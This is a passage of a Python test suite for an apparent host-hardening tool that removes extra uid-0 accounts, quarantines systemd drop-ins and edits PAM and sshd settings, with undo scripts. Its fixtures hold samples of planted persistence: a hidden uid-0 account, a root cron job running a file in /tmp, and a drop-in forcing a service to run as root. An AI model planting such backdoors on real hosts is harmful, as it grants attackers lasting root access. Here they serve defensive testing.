        """An optional module never decides a stack that has another that does; a required or sufficient
        one may be the account check itself: by hand."""
        optional = b"@include common-auth\n@include common-account\naccount optional pam_tacplus.so server=x\n"
        files = {**TestRoundFive.BASE, "/etc/pam.d/sshd": optional}
        assert list(linux_edits.pam(files, "/lib/x86_64-linux-gnu/security/pam_tacplus.so", PLAN)) == [
            "/etc/pam.d/sshd"
        ]
        required = {**files, "/etc/pam.d/sshd": optional.replace(b"optional", b"required")}
        assert linux_edits.pam(required, "/lib/x86_64-linux-gnu/security/pam_tacplus.so", PLAN) is None

    def test_a_line_of_no_known_type_is_an_auth_line_only_and_sssd_never_stands_in(self):
        typo = b"@include common-auth\naccount optional pam_vendor.so\nsesion required pam_limits.so\n"
        files = {**TestRoundFive.BASE, "/etc/pam.d/sshd": typo}
        assert linux_edits.pam(files, "/lib/x86_64-linux-gnu/security/pam_vendor.so", PLAN) is None, (
            "libpam keeps the typo line with auth: the account stack passed before, and would not after"
        )
        sss = (b"@include common-auth\naccount optional pam_vendor.so\n"
               b"account [default=bad success=ok user_unknown=ignore] pam_sss.so\n")  # fmt: skip
        assert (
            linux_edits.pam({**files, "/etc/pam.d/sshd": sss}, "/lib/x86_64-linux-gnu/security/pam_vendor.so", PLAN)
            is None
        )


class TestRoundEight:
    def test_a_stack_whose_only_success_was_the_removed_module_is_kept(self):
        """pam_motd ignores: with the removed module gone, sshd's session stack would open for no one."""
        sshd = b"@include common-auth\n@include common-account\nsession optional pam_vendor.so\nsession optional pam_motd.so motd=/run/motd.dynamic\n"
        files = {**TestRoundFive.BASE, "/etc/pam.d/sshd": sshd}
        assert linux_edits.pam(files, "/lib/x86_64-linux-gnu/security/pam_vendor.so", PLAN) is None
        beside = {**files, "/etc/pam.d/sshd": sshd + b"@include common-session\n"}
        assert list(linux_edits.pam(beside, "/lib/x86_64-linux-gnu/security/pam_vendor.so", PLAN)) == [
            "/etc/pam.d/sshd"
        ]

    def test_sssd_never_stands_in_for_a_local_account_in_a_changed_stack(self):
        sshd = (b"@include common-auth\n@include common-account\nsession optional pam_vendor.so\nsession optional pam_sss.so\n"
                b"session optional pam_motd.so motd=/run/motd.dynamic\n")  # fmt: skip
        files = {**TestRoundFive.BASE, "/etc/pam.d/sshd": sshd}
        assert linux_edits.pam(files, "/lib/x86_64-linux-gnu/security/pam_vendor.so", PLAN) is None


def _account_files(tmp_path: Path) -> tuple[Path, Path]:
    passwd, shadow = tmp_path / "passwd", tmp_path / "shadow"
    passwd.write_text("root:x:0:0:root:/root:/bin/bash\nsvcmaint:x:0:0::/root:/bin/bash\n"
                      "alice:x:1000:1000::/home/alice:/bin/bash\n")  # fmt: skip
    shadow.write_text("root:$6$r:19000:0:99999:7:::\nsvcmaint:$6$s:19000:0:99999:7:::\nalice:$6$a:19000:0:99999:7:::\n")
    passwd.chmod(0o644)
    shadow.chmod(0o640)
    return passwd, shadow


def _uid0_scripts(tmp_path: Path, passwd: Path, shadow: Path, plan: str = "plan-u") -> tuple[str, str]:
    fix, undo = scripts(plan, "h1", [{"op": "remove_uid0", "account": "svcmaint"}], folder_root=str(tmp_path / "q"))
    return tuple(s.replace("/etc/passwd", str(passwd)).replace("/etc/shadow", str(shadow)) for s in (fix, undo))


def test_an_extra_user_id_0_account_is_removed_and_the_undo_puts_it_back(tmp_path):
    passwd, shadow = _account_files(tmp_path)
    before = passwd.read_text(), shadow.read_text()
    fix, undo = _uid0_scripts(tmp_path, passwd, shadow)
    ran = _run(fix, tmp_path)
    assert ran.returncode == 0 and "posture: 1 done svcmaint" in ran.stdout, ran.stdout + ran.stderr
    assert "svcmaint" not in passwd.read_text() and "svcmaint" not in shadow.read_text()
    assert "alice:x:1000" in passwd.read_text() and "root:$6$r" in shadow.read_text()
    assert oct(passwd.stat().st_mode & 0o777) == "0o644" and oct(shadow.stat().st_mode & 0o777) == "0o640"
    ran = _run(undo, tmp_path, rooted=True)
    assert ran.returncode == 0 and "posture: 1 done svcmaint" in ran.stdout, ran.stdout + ran.stderr
    assert sorted(passwd.read_text().splitlines()) == sorted(before[0].splitlines())
    assert sorted(shadow.read_text().splitlines()) == sorted(before[1].splitlines())
    assert oct(shadow.stat().st_mode & 0o777) == "0o640"
    again = _run(undo, tmp_path, rooted=True)
    assert "skipped" in again.stdout and passwd.read_text().count("svcmaint:") == 1


def test_an_account_no_longer_user_id_0_is_left_alone(tmp_path):
    passwd, shadow = _account_files(tmp_path)
    passwd.write_text(passwd.read_text().replace("svcmaint:x:0:0", "svcmaint:x:1001:1001"))
    before = passwd.read_text(), shadow.read_text()
    fix, _ = _uid0_scripts(tmp_path, passwd, shadow, plan="plan-w")
    ran = _run(fix, tmp_path)
    assert "posture: 1 skipped svcmaint is not an extra user id 0 account now" in ran.stdout
    assert (passwd.read_text(), shadow.read_text()) == before


CHMOD_FAILS_ON_THE_SECOND_FILE = '#!/bin/sh\ncase "$*" in *"/shadow"*) exit 1 ;; esac\nexec chmod.real "$@"\n'


def _failing_chmod(tmp_path: Path) -> str:
    """A chmod that refuses the second password file (as `chattr +i` or a full disk would)."""
    real = shutil.which("chmod")
    return CHMOD_FAILS_ON_THE_SECOND_FILE.replace("chmod.real", real)


def test_rewritten_password_files_keep_their_selinux_label(tmp_path):
    passwd, shadow = _account_files(tmp_path)
    fix, undo = _uid0_scripts(tmp_path, passwd, shadow, plan="plan-l")
    selinux = {k: SELINUX_ON[k] for k in ("selinuxenabled", "chcon")}
    assert _run(fix, tmp_path, **selinux).returncode == 0
    assert _run(undo, tmp_path, rooted=True, **selinux).returncode == 0
    labels = [line for line in (tmp_path / "tools.log").read_text().splitlines() if line.startswith("chcon")]
    assert [line.split()[1] for line in labels] == [f"--reference={passwd}", f"--reference={shadow}"] * 2
    assert all(line.split()[-1].startswith(f"{tmp_path}/q/") for line in labels), "labelled before the move"


def test_a_name_on_more_than_one_password_line_is_left_to_a_person(tmp_path):
    passwd, shadow = _account_files(tmp_path)
    passwd.write_text(passwd.read_text() + "svcmaint:x:1002:1002::/home/svcmaint:/bin/sh\n")
    before = passwd.read_text(), shadow.read_text()
    fix, _ = _uid0_scripts(tmp_path, passwd, shadow, plan="plan-d")
    ran = _run(fix, tmp_path)
    assert "posture: 1 skipped svcmaint is on more than one line of" in ran.stdout
    assert (passwd.read_text(), shadow.read_text()) == before


def test_a_fix_that_stops_after_the_first_file_is_still_undone(tmp_path):
    passwd, shadow = _account_files(tmp_path)
    before = passwd.read_text(), shadow.read_text()
    fix, undo = _uid0_scripts(tmp_path, passwd, shadow, plan="plan-h")
    ran = _run(fix, tmp_path, chmod=_failing_chmod(tmp_path))
    assert "posture: 1 failed svcmaint" in ran.stdout and "svcmaint" not in passwd.read_text()
    ran = _run(undo, tmp_path, rooted=True)
    assert "posture: 1 done svcmaint" in ran.stdout, ran.stdout + ran.stderr
    assert sorted(passwd.read_text().splitlines()) == sorted(before[0].splitlines())
    assert sorted(shadow.read_text().splitlines()) == sorted(before[1].splitlines())


def test_an_undo_that_stops_after_the_first_file_finishes_when_run_again(tmp_path):
    passwd, shadow = _account_files(tmp_path)
    before = passwd.read_text(), shadow.read_text()
    fix, undo = _uid0_scripts(tmp_path, passwd, shadow, plan="plan-i")
    assert "posture: 1 done svcmaint" in _run(fix, tmp_path).stdout
    half = _run(undo, tmp_path, rooted=True, chmod=_failing_chmod(tmp_path))
    assert "posture: 1 failed svcmaint" in half.stdout and "svcmaint" in passwd.read_text()
    (tmp_path / "stubs" / "chmod").unlink()  # the cause is gone (the sandbox keeps its tools between runs)
    again = _run(undo, tmp_path, rooted=True)
    assert "posture: 1 done svcmaint" in again.stdout, again.stdout + again.stderr
    assert sorted(passwd.read_text().splitlines()) == sorted(before[0].splitlines())
    assert sorted(shadow.read_text().splitlines()) == sorted(before[1].splitlines())


# chcon refuses unless the new file is still in quarantine: the label must be set before the move
SELINUX_ON = {"selinuxenabled": "#!/bin/sh\nexit 0\n",
              "chcon": '#!/bin/sh\necho "chcon $*" >> "$LOG"\neval f=\\${$#}\n[ -e "$f" ] || exit 1\n',
              "restorecon": '#!/bin/sh\necho "restorecon $*" >> "$LOG"\n'}  # fmt: skip


def _label_calls(tmp_path: Path) -> list[str]:
    log = tmp_path / "tools.log"
    return (
        [line for line in log.read_text().splitlines() if line.startswith(("chcon", "restorecon"))]
        if log.exists()
        else []
    )


def test_an_edited_file_and_its_undo_keep_the_file_s_selinux_label(tmp_path):
    crontab = tmp_path / "crontab"
    crontab.write_text("* * * * * root /tmp/x\n")
    new = b"# off\n"
    step = _file_step("edit", crontab, check="none", new_sha256=hashlib.sha256(new).hexdigest(),
                      new_base64=base64.b64encode(new).decode())  # fmt: skip
    fix, undo = scripts("plan-s", "h1", [step], folder_root=str(tmp_path / "q"))
    assert _run(fix, tmp_path, **SELINUX_ON).returncode == 0 and crontab.read_bytes() == new
    assert _label_calls(tmp_path) == [f"chcon --reference={crontab} -- {tmp_path}/q/plan-s/1.new"]
    (tmp_path / "tools.log").unlink()
    assert _run(undo, tmp_path, rooted=True, **SELINUX_ON).returncode == 0
    assert crontab.read_text() == "* * * * * root /tmp/x\n"
    assert _label_calls(tmp_path) == [f"chcon --reference={crontab} -- {tmp_path}/q/plan-s/1.back"]


def test_a_file_put_where_none_is_gets_the_policy_s_label(tmp_path):
    from src.posture.remediation.host_fix_script import COMMON

    new, target = tmp_path / "new", tmp_path / "etc-file"
    new.write_text("x\n")
    ran = _run(
        COMMON.format(folder=str(tmp_path / "q")) + f"put {new} {target} && echo placed\n", tmp_path, **SELINUX_ON
    )
    assert "placed" in ran.stdout and target.read_text() == "x\n", ran.stdout + ran.stderr
    assert _label_calls(tmp_path) == [f"restorecon -- {target}"]


def test_without_selinux_no_label_tool_runs(tmp_path):
    crontab = tmp_path / "crontab"
    crontab.write_text("x\n")
    new = b"# off\n"
    step = _file_step("edit", crontab, check="none", new_sha256=hashlib.sha256(new).hexdigest(),
                      new_base64=base64.b64encode(new).decode())  # fmt: skip
    fix, _ = scripts("plan-t", "h1", [step], folder_root=str(tmp_path / "q"))
    off = {**SELINUX_ON, "selinuxenabled": "#!/bin/sh\nexit 1\n"}
    assert _run(fix, tmp_path, **off).returncode == 0 and crontab.read_bytes() == new
    assert _label_calls(tmp_path) == []


def test_a_label_that_cannot_be_set_leaves_the_file_as_it_was(tmp_path):
    crontab = tmp_path / "crontab"
    crontab.write_text("* * * * * root /tmp/x\n")
    new = b"# off\n"
    step = _file_step("edit", crontab, check="none", new_sha256=hashlib.sha256(new).hexdigest(),
                      new_base64=base64.b64encode(new).decode())  # fmt: skip
    fix, undo = scripts("plan-f", "h1", [step], folder_root=str(tmp_path / "q"))
    refused = {**SELINUX_ON, "chcon": "#!/bin/sh\nexit 1\n"}
    ran = _run(fix, tmp_path, **refused)
    assert ran.returncode != 0 and f"posture: 1 failed {crontab}" in ran.stdout, ran.stdout + ran.stderr
    assert crontab.read_text() == "* * * * * root /tmp/x\n"
    assert not (tmp_path / "q" / "plan-f" / "done").exists()
    assert "the fix did not change" in _run(undo, tmp_path, rooted=True).stdout


# --- a library a running program still has loaded, and a unit drop-in that only a restart drops ----


def _mapping(path: Path) -> subprocess.Popen:
    """A process that has `path` mapped, as a service that preloads a library has it."""
    import sys

    code = ("import mmap, sys, time\nf = open(sys.argv[1], 'rb')\nm = mmap.mmap(f.fileno(), 0, prot=mmap.PROT_READ)\n"
            "print('mapped', flush=True)\ntime.sleep(60)\n")  # fmt: skip
    proc = subprocess.Popen([sys.executable, "-c", code, str(path)], stdout=subprocess.PIPE, text=True)
    assert proc.stdout.readline().strip() == "mapped"
    return proc


def test_the_check_names_a_program_that_has_the_file_loaded(tmp_path):
    lib = tmp_path / "libsysmon.so"
    lib.write_bytes(b"\x7fELF" + b"\0" * 4096)
    proc = _mapping(lib)
    try:
        ran = subprocess.run(["bash", "-c", _check_script(), "check"], input=f"F\t{lib}\n", capture_output=True,
                             text=True, timeout=60, env={"PATH": "/usr/bin:/bin:/usr/sbin:/sbin", "LC_ALL": "C"})  # fmt: skip
    finally:
        proc.kill()
        proc.wait()
        proc.stdout.close()
    found = host_fix._answers(ran.stdout)
    loaded = [a for a in found[1] if a["kind"] == "L"]
    assert loaded and f"[{proc.pid}]" in loaded[0]["who"], ran.stdout


def test_a_library_still_loaded_is_not_planned_for_quarantine():
    actions = [{"action": "quarantine", "path": "/usr/lib/postgresql/16/lib/pg_sysmon.so", "finding": "f1",
                "rule": "persistence.unowned_autorun"}]  # fmt: skip
    t_line = "T\t1\tf\t755\t0\t0\t2049:12\t" + "a" * 64 + "\tno\t-\t-\t-\t2049:11\tno"
    stdout = f"{t_line}\nL\t1\tpostgres[812] in postgresql@16-main.service"
    plan = TestSteps()._plan(actions, stdout)
    assert plan.steps == []
    assert any("still loaded by postgres[812] in postgresql@16-main.service" in n for n in plan.notes), plan.notes


_DROPIN_T = "T\t1\tf\t644\t0\t0\t2049:12\t" + "a" * 64 + "\tno\t-\t-\t-\t2049:11\tno"


def test_a_drop_in_that_moved_a_service_to_root_names_that_service_to_restart():
    path = "/etc/systemd/system/redis-server.service.d/override.conf"
    actions = [{"action": "quarantine", "path": path, "finding": "f1", "rule": "triage.service_runs_as_root",
                "service": "redis-server.service"}]  # fmt: skip
    plan = TestSteps()._plan(actions, _DROPIN_T + "\nW\t2\tyes\nB\t3\tyes\t-")
    (step,) = plan.steps
    assert step["op"] == "quarantine" and step["restart"] == "redis-server.service" and step["not_root"] is True
    assert any("redis-server.service is restarted" in n for n in plan.notes), plan.notes


@pytest.mark.parametrize(("service", "answer", "restart", "said"), [
    ("cron.service", "yes\t-", "cron.service", None),  # an ordinary service: restarted, back if it fails
    ("dbus.service", "yes\tdbus.socket", None, "is started on demand through dbus.socket"),  # Debian's bus
    ("dbus.service", "no\tdbus.socket", None, "is started early in boot"),  # Ubuntu's bus
    ("nftables.service", "no\t-", None, "is started early in boot"),  # its stop flushes the ruleset
    ("docker.service", "yes\tdocker.socket", None, "through docker.socket"),  # a restart stops every container
    ("redis-server.service", None, None, "did not say how systemd starts it"),
])  # fmt: skip
def test_a_drop_in_restarts_its_service_unless_the_host_needs_it_running(service, answer, restart, said):
    """2026-12-04 (redis-server.service.d/container.conf): a drop-in moved with no restart changes the
    service only at its next start, an outage left for a reboot while the rescan calls it fixed. So a
    drop-in's service is restarted (when running) and the file goes back if it does not run again. Not
    the services the host itself runs on (the bus, the network, the firewall, docker): systemd says which
    (DefaultDependencies=no, or started through a socket), and their drop-in is left for a person."""
    path = f"/etc/systemd/system/{service}.d/override.conf"
    actions = [{"action": "quarantine", "path": path, "finding": "f1", "rule": "persistence.unowned_autorun"}]
    assert host_fix._requests(actions[0]) == [f"F\t{path}", f"B\t{service}"]
    plan = TestSteps()._plan(actions, _DROPIN_T + (f"\nB\t2\t{answer}" if answer else ""))
    assert [(s["restart"], s["not_root"]) for s in plan.steps] == ([(restart, False)] if restart else []), plan.notes
    if said:
        assert any(said in n and "by hand" in n for n in plan.notes), plan.notes


@pytest.mark.parametrize(("path", "planned"), [
    ("/etc/systemd/system/postgresql@.service.d/root.conf", True),  # a template's drop-in
    ("/etc/systemd/system/redis.service.d/root.conf", True),  # an alias's (systemd says whether it applies)
    ("/etc/systemd/system/service.d/root.conf", True),  # every service's
    ("/run/systemd/system/redis-server.service", True),  # a copy of the unit
    ("/etc/systemd/system/redis-server.service.d/sub/x.conf", False),  # not where systemd reads drop-ins
    ("/usr/lib/systemd/system/redis-server.service.d/x.conf", False),  # the package's own
    ("/etc/systemd/user/redis-server.service.d/x.conf", False),
])  # fmt: skip
def test_a_service_moved_to_root_is_fixed_only_through_an_admins_unit_file_or_drop_in(path, planned):
    from src.posture.remediation import linux_fixes

    action, why = linux_fixes.action(_finding("triage.service_runs_as_root", name=path, version="redis-server.service",
                                              scanner="posture-triage-services"))  # fmt: skip
    assert (action is not None) is planned, (action, why)


@pytest.mark.parametrize(("answer", "restart"), [("yes", "redis-server.service"), ("no", None)])
def test_systemd_on_the_host_says_whether_the_file_applies_to_the_flagged_service(answer, restart):
    # a lying host may name another service's unit (sshd.service): systemd's own view of that unit decides
    actions = [{"action": "quarantine", "path": "/etc/systemd/system/sshd.service", "finding": "f1",
                "rule": "triage.service_runs_as_root", "service": "redis-server.service"}]  # fmt: skip
    assert host_fix._requests(actions[0])[1] == "W\tredis-server.service\t/etc/systemd/system/sshd.service"
    plan = TestSteps()._plan(actions, _DROPIN_T + f"\nW\t2\t{answer}\nB\t3\tyes\t-")
    assert [s["restart"] for s in plan.steps] == ([restart] if restart else []), plan.notes
    if not restart:
        assert any("systemd does not apply it to redis-server.service" in n for n in plan.notes), plan.notes


def test_one_drop_in_for_several_running_services_restarts_each():
    path = "/etc/systemd/system/postgresql@.service.d/root.conf"
    actions = [{"action": "quarantine", "path": path, "finding": f, "rule": "triage.service_runs_as_root", "service": s}
               for f, s in (("f1", "postgresql@15-main.service"), ("f2", "postgresql@16-main.service"))]  # fmt: skip
    # one F for the shared path (request 1), then each service's W and B (requests 2 to 5)
    answers = "W\t2\tyes\nB\t3\tyes\t-\nW\t4\tyes\nB\t5\tyes\t-"
    (step,) = TestSteps()._plan(actions, f"{_DROPIN_T}\n{answers}").steps
    assert step["restart"] == "postgresql@15-main.service,postgresql@16-main.service" and step["findings"] == [
        "f1",
        "f2",
    ]


def test_the_check_asks_systemd_which_files_apply_to_a_unit():
    ran = subprocess.run(["bash", "-c", _check_script(), "check"], input="W\tno-such-posture.service\t/etc/x\nW\tbad name\t/x\n",
                         capture_output=True, text=True, timeout=60, env={"PATH": "/usr/bin:/bin:/usr/sbin:/sbin", "LC_ALL": "C"})  # fmt: skip
    found = host_fix._answers(ran.stdout)
    assert found[1] == [{"kind": "W", "applies": False}] and found[2] == [{"kind": "X"}], ran.stdout


def test_every_service_of_a_shared_drop_in_must_run_again_or_it_goes_back(tmp_path):
    dropin, step, tools = _dropin(tmp_path)
    (tmp_path / "state" / "fails").touch()
    fix, undo = scripts("plan-two", "h1", [{**step, "restart": "a.service,b.service"}], folder_root=str(tmp_path / "q"))
    ran = _run(fix, tmp_path, **tools)
    assert "a.service did not run again without it; put back" in ran.stdout and dropin.exists(), ran.stdout
    log = (tmp_path / "tools.log").read_text()
    assert "try-restart -- a.service" in log and "try-restart -- b.service" in log


def test_the_fix_skips_a_file_another_program_has_loaded(tmp_path):
    lib = tmp_path / "libsysmon.so"
    lib.write_bytes(b"\x7fELF" + b"\0" * 4096)
    step = _file_step("quarantine", lib, unit="-", running="-", enabled="-", active="-")
    fix, _ = scripts("plan-ld", "h1", [step], folder_root=str(tmp_path / "q"))
    proc = _mapping(lib)
    try:
        ran = _run(fix, tmp_path)
    finally:
        proc.kill()
        proc.wait()
        proc.stdout.close()
    assert "still loaded by" in ran.stdout and f"[{proc.pid}]" in ran.stdout, ran.stdout + ran.stderr
    assert lib.exists(), "a file a running program has loaded is never moved"


SYSTEMCTL = """#!/bin/sh
echo "systemctl $*" >> "$LOG"
case "$1" in
  is-active)
    if [ -e "$STATE/dying" ]; then  # active once just after the restart, then dead (a simple unit that exits)
      [ -e "$STATE/seen" ] && { echo failed; exit 3; }
      touch "$STATE/seen"
    fi
    case "$*" in *--quiet*) [ -e "$STATE/active" ] && exit 0; exit 3 ;; esac  # --quiet prints nothing
    [ -e "$STATE/active" ] && { echo active; exit 0; }; echo inactive; exit 3 ;;
  try-restart|restart) [ -e "$STATE/fails" ] && rm -f "$STATE/active"; [ -e "$STATE/dies" ] && touch "$STATE/dying"; exit 0 ;;
  show) case "$*" in
      *MainPID*) [ -e "$STATE/root" ] && echo 1 || echo 4242 ;;
      *NRestarts*) n=$(cat "$STATE/restarts" 2>/dev/null || echo 0); echo "$n"
        [ -e "$STATE/flaps" ] && echo $((n + 1)) > "$STATE/restarts" ;;
    esac ;;
esac
exit 0
"""


def _dropin(tmp_path: Path) -> tuple[Path, dict, dict]:
    folder = tmp_path / "redis-server.service.d"
    folder.mkdir()
    dropin = folder / "override.conf"
    dropin.write_text("[Service]\nUser=root\n")
    state = tmp_path / "state"
    state.mkdir()
    (state / "active").touch()
    step = _file_step("quarantine", dropin, unit="-", running="-", enabled="-", active="-",
                      restart="redis-server.service")  # fmt: skip
    return dropin, step, {"systemctl": SYSTEMCTL.replace("$STATE", str(state))}


def test_a_quarantined_drop_in_restarts_its_service_and_the_undo_too(tmp_path):
    dropin, step, tools = _dropin(tmp_path)
    fix, undo = scripts("plan-dr", "h1", [step], folder_root=str(tmp_path / "q"))
    ran = _run(fix, tmp_path, **tools)
    assert ran.returncode == 0 and f"posture: 1 done {dropin}" in ran.stdout, ran.stdout + ran.stderr
    assert not dropin.exists()
    log = (tmp_path / "tools.log").read_text().splitlines()
    assert "systemctl daemon-reload" in log and "systemctl try-restart -- redis-server.service" in log
    (tmp_path / "tools.log").unlink()
    ran = _run(undo, tmp_path, rooted=True, **tools)
    assert dropin.exists() and "systemctl try-restart -- redis-server.service" in (tmp_path / "tools.log").read_text()


def test_a_service_that_will_not_run_without_its_drop_in_gets_it_back(tmp_path):
    dropin, step, tools = _dropin(tmp_path)
    (tmp_path / "state" / "fails").touch()  # the service does not come back up without it
    fix, _ = scripts("plan-df", "h1", [step], folder_root=str(tmp_path / "q"))
    ran = _run(fix, tmp_path, **tools)
    assert "posture: 1 failed" in ran.stdout and "did not run again without it; put back" in ran.stdout, ran.stdout
    assert dropin.read_text() == "[Service]\nUser=root\n"


def test_the_shell_reads_a_service_name_from_a_cgroup_line():
    from src.posture.remediation.host_fix_script import COMMON

    script = COMMON.format(folder="/nonexistent")
    line = next(li for li in script.splitlines() if "/proc/$pid/cgroup" in li)
    sed = line.split("sed -n ", 1)[1].split(' "/proc', 1)[0].strip("'")
    out = subprocess.run(["sed", "-n", sed], input="0::/system.slice/postgresql@16-main.service\n",
                         capture_output=True, text=True).stdout  # fmt: skip
    assert out == "postgresql@16-main.service\n"


def test_host_based_sshd_settings_are_fixed_like_the_others():
    from src.posture.remediation import linux_fixes

    for rule, keyword, value in (("triage.sshd_hostbased_auth", "HostbasedAuthentication", "no"),
                                 ("triage.sshd_rhosts_honoured", "IgnoreRhosts", "yes")):  # fmt: skip
        action, why = linux_fixes.action(_finding(rule, name="sshd", version="yes", scanner="posture-triage-sshd"))
        assert why is None and action["action"] == "edit_file" and action["edit"] == "sshd", (rule, why)
        assert (action["keyword"], action["value"]) == (keyword, value)
        content = f"{keyword} {'yes' if value == 'no' else 'no'}\n".encode()
        assert linux_edits.sshd(content, keyword, value, False, PLAN).split(b"\n")[1] == f"{keyword} {value}".encode()


def test_a_service_moved_to_root_loses_what_moved_it_and_no_password_goes_to_a_person():
    from src.posture.remediation import linux_fixes

    dropin = "/etc/systemd/system/redis-server.service.d/override.conf"
    action, why = linux_fixes.action(_finding("triage.service_runs_as_root", name=dropin, version="redis-server.service",
                                              scanner="posture-triage-services"))  # fmt: skip
    assert why is None and (action["action"], action["path"]) == ("quarantine", dropin)
    packaged = "/usr/lib/systemd/system/redis-server.service"
    action, why = linux_fixes.action(
        _finding("triage.service_runs_as_root", name=packaged, scanner="posture-triage-services")
    )
    assert action is None and why
    for name in ("redis:redis-server.service", "postgresql:/etc/postgresql/16/main/pg_hba.conf"):
        action, why = linux_fixes.action(
            _finding("triage.service_no_auth", name=name, scanner="posture-triage-services")
        )
        assert action is None and ("restart redis" in why or "reload PostgreSQL" in why)


def test_a_service_still_running_as_root_from_before_is_restarted():
    from src.posture.remediation import linux_fixes

    action, why = linux_fixes.action(_finding("triage.service_runs_as_root", name="unit:redis-server.service",
                                              version="redis-server.service", scanner="posture-triage-services"))  # fmt: skip
    assert why is None and (action["action"], action["unit"]) == ("restart_service", "redis-server.service")
    actions = [{"action": "restart_service", "unit": "redis-server.service", "finding": "f1", "rule": "triage.service_runs_as_root"},
               {"action": "restart_service", "unit": "a.service", "finding": "f2", "rule": "triage.service_runs_as_root"},
               {"action": "restart_service", "unit": "b.service", "finding": "f3", "rule": "triage.service_runs_as_root"}]  # fmt: skip
    stdout = "S\t1\tactive\t0\nS\t2\tactive\t112\nS\t3\tinactive\t-"
    plan = TestSteps()._plan(actions, stdout)
    assert [(s["op"], s["unit"]) for s in plan.steps] == [("restart", "redis-server.service")]
    assert any(n.startswith("a.service:") and "no longer runs as root" in n for n in plan.notes)
    assert any(n.startswith("b.service:") and "not running" in n for n in plan.notes)


RESTART_SYSTEMCTL = """#!/bin/sh
echo "systemctl $*" >> "$LOG"
case "$1 $2" in
  "show -p") [ -e "$STATE/restarted" ] && echo $ALIVE || echo 1 ;;
  "try-restart --") touch "$STATE/restarted" ;;
  "is-active --") echo active ;;
esac
exit 0
"""


def test_the_restart_runs_and_is_checked_and_the_undo_says_it_is_not_undone(tmp_path):
    state = tmp_path / "state"
    state.mkdir()
    # before the restart its main process is pid 1 (root); after, this test's own process (not root)
    tools = {"systemctl": RESTART_SYSTEMCTL.replace("$STATE", str(state)).replace("$ALIVE", str(os.getpid()))}
    fix, undo = scripts(
        "plan-rs", "h1", [{"op": "restart", "unit": "redis-server.service"}], folder_root=str(tmp_path / "q")
    )
    ran = _run(fix, tmp_path, **tools)
    assert "posture: 1 done redis-server.service" in ran.stdout, ran.stdout + ran.stderr
    assert "systemctl try-restart -- redis-server.service" in (tmp_path / "tools.log").read_text()
    assert "not started again here" not in _run(undo, tmp_path, rooted=True, **tools).stdout
    assert "skipped" in _run(undo, tmp_path, rooted=True, **tools).stdout


def test_the_check_says_whether_a_unit_runs_and_as_whom():
    ran = subprocess.run(["bash", "-c", _check_script(), "check"], input="S\tno-such-unit-posture.service\nS\tbad name\n",
                         capture_output=True, text=True, timeout=60, env={"PATH": "/usr/bin:/bin:/usr/sbin:/sbin", "LC_ALL": "C"})  # fmt: skip
    found = host_fix._answers(ran.stdout)
    assert found[1][0]["kind"] == "S" and found[1][0]["active"] != "active" and found[1][0]["uid"] == "-"
    assert found[2] == [{"kind": "X"}]


def _named_in(script_common: str, etc: Path, path: str) -> str:
    """The shared named_in function run against a stand-in /etc."""
    body = script_common.replace("/etc", str(etc))
    ran = subprocess.run(["bash", "-c", body + f'\nnamed_in "{path}"'], capture_output=True, text=True, timeout=30,
                         env={"PATH": "/usr/bin:/bin", "LC_ALL": "C"})  # fmt: skip
    return ran.stdout


def test_a_library_a_config_names_is_found_whatever_runs_now(tmp_path):
    from src.posture.remediation.host_fix_script import COMMON

    etc = tmp_path / "etc"
    (etc / "postgresql/16/main/conf.d").mkdir(parents=True)
    (etc / "postgresql/16/main/conf.d/90-sysmon.conf").write_text("shared_preload_libraries = 'pg_sysmon'\n")
    (etc / "nginx").mkdir()
    (etc / "nginx/nginx.conf").write_text("# load_module modules/ngx_old.so;\nworker_processes 1;\n")
    common = COMMON.format(folder=str(tmp_path / "q"))
    assert "90-sysmon.conf" in _named_in(common, etc, "/usr/lib/postgresql/16/lib/pg_sysmon.so")
    assert _named_in(common, etc, "/usr/lib/nginx/modules/ngx_old.so").strip() == "", "a comment names nothing"
    assert _named_in(common, etc, "/usr/local/bin/pg_sysmon").strip() == "", "only shared libraries are judged"


def test_a_library_a_config_names_is_not_planned_for_quarantine():
    actions = [{"action": "quarantine", "path": "/usr/lib/postgresql/16/lib/pg_sysmon.so", "finding": "f1",
                "rule": "integrity.unowned_program"}]  # fmt: skip
    t_line = "T\t1\tf\t755\t0\t0\t2049:12\t" + "a" * 64 + "\tno\t-\t-\t-\t2049:11\tno"
    plan = TestSteps()._plan(actions, f"{t_line}\nC\t1\t/etc/postgresql/16/main/conf.d/90-sysmon.conf")
    assert plan.steps == []
    assert any("named in /etc/postgresql/16/main/conf.d/90-sysmon.conf" in n for n in plan.notes), plan.notes


def test_a_service_that_starts_then_dies_without_its_drop_in_gets_it_back(tmp_path):
    dropin, step, tools = _dropin(tmp_path)
    (tmp_path / "state" / "dies").touch()  # systemd says active once it forked; a moment later it is dead
    fix, _ = scripts("plan-dd", "h1", [step], folder_root=str(tmp_path / "q"))
    ran = _run(fix, tmp_path, **tools)
    assert "did not run again without it; put back" in ran.stdout, ran.stdout + ran.stderr
    assert dropin.read_text() == "[Service]\nUser=root\n"


def test_a_service_still_root_after_its_drop_in_went_is_a_failure_not_done(tmp_path):
    dropin, step, tools = _dropin(tmp_path)
    (tmp_path / "state" / "root").touch()  # its main process is still root (pid 1 here)
    fix, _ = scripts("plan-dr2", "h1", [{**step, "not_root": True}], folder_root=str(tmp_path / "q"))
    ran = _run(fix, tmp_path, **tools)
    assert "still runs as root: something else makes it" in ran.stdout and "posture: 1 done" not in ran.stdout, (
        ran.stdout
    )
    assert not dropin.exists(), "the drop-in stays quarantined: the service runs, and the undo can put it back"


def test_an_etc_copy_of_a_unit_is_put_back_when_the_service_will_not_run_without_it(tmp_path):
    unit = tmp_path / "redis-server.service"
    unit.write_text("[Service]\nUser=root\n")
    state = tmp_path / "state"
    state.mkdir()
    (state / "active").touch()
    (state / "fails").touch()
    step = _file_step("quarantine", unit, unit="redis-server.service", running="-", enabled="enabled", active="active",
                      how="shadow", restart="redis-server.service", not_root=True)  # fmt: skip
    fix, _ = scripts("plan-sh", "h1", [step], folder_root=str(tmp_path / "q"))
    ran = _run(fix, tmp_path, systemctl=SYSTEMCTL.replace("$STATE", str(state)))
    assert "did not run again without it; put back" in ran.stdout and unit.exists(), ran.stdout + ran.stderr


def test_any_other_etc_copy_of_a_unit_is_moved_as_before_and_never_put_back(tmp_path):
    # a unit that refuses a manual restart (RefuseManualStop) must not keep a planted /etc copy over it
    unit = tmp_path / "auditd.service"
    unit.write_text("[Service]\nExecStart=/opt/x\n")
    state = tmp_path / "state"
    state.mkdir()
    (state / "active").touch()
    (state / "fails").touch()
    step = _file_step("quarantine", unit, unit="auditd.service", running="-", enabled="enabled", active="active",
